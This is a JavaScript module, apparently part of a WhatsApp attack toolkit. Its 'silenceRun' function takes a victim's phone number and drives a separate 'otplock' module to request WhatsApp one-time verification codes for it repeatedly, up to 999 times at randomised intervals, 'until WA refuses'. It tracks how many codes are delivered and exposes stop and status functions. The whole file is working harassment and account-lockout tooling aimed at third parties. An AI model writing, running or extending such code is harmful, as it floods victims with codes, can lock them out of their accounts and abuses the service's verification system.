'use strict'
const chalk = require('chalk')

let _running = false
let _target = null
let _stats = { sent: 0, errors: 0, otp: 0, calls: 0, startedAt: 0, stopReason: null, endedAt: null, lastReason: null }

function _rand(a,b){return Math.floor(Math.random()*(b-a)+a)}
function _digits(s){return String(s||'').replace(/\D/g,'')}
function _splitNumber(d) {
  const len = d.length
  if (len >= 12) return { cc: d.slice(0, len-10), phone: d.slice(-10) }
  if (len >= 11) return { cc: d.slice(0, len-10), phone: d.slice(-10) }
  return { cc: '1', phone: d }
}

async function silenceRun(mainSock, targetNum, opts = {}) {
  if (_running) throw new Error('silence already running — stop it first')
  const d = _digits(targetNum)
  if (!d) throw new Error('invalid number')

  _running = true
  _target = d
  _stats = { sent: 0, errors: 0, otp: 0, calls: 0, startedAt: Date.now(), stopReason: null, endedAt: null, lastReason: null }

  const { cc, phone } = _splitNumber(d)
  const otplock = require('./otplock')
  const job = otplock.start(cc, phone, {
    maxAttempts: 999,
    minMs: opts.minGap || 6000,
    maxMs: opts.maxGap || 20000
  })

  console.log(chalk.green(`[SILENCE-V2] ${d} | cc=${cc} phone=${phone} | job=${job.id} | firing until WA refuses`))

  while (_running) {
    if (job.stopReason) {
      _stats.stopReason = job.stopReason
      console.log(chalk.red(`[SILENCE-V2] WA REFUSED: "${job.stopReason}" after ${job.attempts} attempts (${job.sent} codes delivered) — HALT`))
      break
    }
    _stats.sent = job.attempts
    _stats.otp = job.sent
    _stats.errors = job.attempts - job.sent
    _stats.lastReason = job.history.length ? job.history[job.history.length-1].reason : null
    await new Promise(r => setTimeout(r, 2000))
  }

  _running = false
  _stats.endedAt = Date.now()
  try { otplock.stop(job.id) } catch {}
  console.log(chalk.red(`[SILENCE-V2] ended | reason=${_stats.stopReason || 'manual'} | total_attempts=${_stats.sent} delivered=${_stats.otp}`))
  return silenceStatus()
}

function silenceStop() {
  _running = false
  try { require('./otplock').stopAll() } catch {}
  return true
}

function silenceStatus() {
  return {
    running: _running,
    target: _target,
    sent: _stats.sent,
    otp_sent: _stats.otp,
    errors: _stats.errors,
    lastReason: _stats.lastReason,
    stopReason: _stats.stopReason,
    startedAt: _stats.startedAt,
    endedAt: _stats.endedAt,
    elapsedMs: _stats.startedAt ? (Date.now() - _stats.startedAt) : 0
  }
}

module.exports = { silenceRun, silenceStop, silenceStatus }
